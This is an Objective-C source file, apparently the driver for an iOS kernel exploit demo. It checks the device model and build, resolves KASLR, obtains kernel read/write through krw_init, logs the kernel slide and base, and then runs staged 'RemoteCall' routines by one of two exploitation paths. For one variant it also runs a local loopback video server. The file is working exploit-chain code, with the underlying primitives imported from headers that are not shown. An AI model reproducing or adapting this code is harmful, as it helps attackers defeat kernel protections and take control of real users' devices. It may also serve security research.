#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <arpa/inet.h>
#import <netinet/in.h>
#import <sys/socket.h>
#import <unistd.h>

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

static void RunRemoteCallFlow(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}

static int gDriftServerFD = -1;

static void StopDriftVideoServer(void)
{
    int fd = gDriftServerFD;
    gDriftServerFD = -1;
    if (fd >= 0) {
        shutdown(fd, SHUT_RDWR);
        close(fd);
    }
}

static BOOL StartDriftVideoServer(NSString *path, uint16_t *portOut)
{
    StopDriftVideoServer();
    NSData *video = [NSData dataWithContentsOfFile:path];
    if (!video.length) return NO;
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return NO;
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = 0;
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0 ||
        listen(fd, 4) != 0) {
        close(fd);
        return NO;
    }
    socklen_t len = sizeof(addr);
    if (getsockname(fd, (struct sockaddr *)&addr, &len) != 0) {
        close(fd);
        return NO;
    }
    gDriftServerFD = fd;
    uint16_t port = ntohs(addr.sin_port);
    if (portOut) *portOut = port;
    NSString *servedPath = [path copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        while (gDriftServerFD >= 0) {
            int client = accept(fd, NULL, NULL);
            if (client < 0) break;
            setsockopt(client, SOL_SOCKET, SO_NOSIGPIPE, &one, sizeof(one));
            char request[2048];
            (void)recv(client, request, sizeof(request) - 1, 0);
            NSData *payload = [NSData dataWithContentsOfFile:servedPath];
            NSString *header = [NSString stringWithFormat:
                @"HTTP/1.0 200 OK\r\nContent-Type: video/mp4\r\n"
                 "Content-Length: %lu\r\nConnection: close\r\n\r\n",
                (unsigned long)payload.length];
            NSData *head = [header dataUsingEncoding:NSUTF8StringEncoding];
            const uint8_t *bytes = head.bytes;
            size_t remaining = head.length;
            while (remaining) {
                ssize_t sent = send(client, bytes, remaining, 0);
                if (sent <= 0) break;
                bytes += sent;
                remaining -= (size_t)sent;
            }
            bytes = payload.bytes;
            remaining = payload.length;
            while (remaining) {
                ssize_t sent = send(client, bytes, remaining, 0);
                if (sent <= 0) break;
                bytes += sent;
                remaining -= (size_t)sent;
            }
            close(client);
        }
    });
    return YES;
}

void RemoteCallRunVideo(NSString *videoPath, void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        uint16_t port = 0;
        NSString *name = videoPath.lastPathComponent;
        if (!name.length || !StartDriftVideoServer(videoPath, &port)) {
            if (report) report(DemoPhaseFailed);
            return;
        }
        NSString *url = [NSString stringWithFormat:
            @"http://127.0.0.1:%u/%@", port, name];
        setenv("DRIFT_VIDEO_URL", url.UTF8String, 1);
        setenv("DRIFT_VIDEO_FILENAME", name.UTF8String, 1);
        RunRemoteCallFlow(report);
        StopDriftVideoServer();
    });
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RunRemoteCallFlow(report);
    });
}
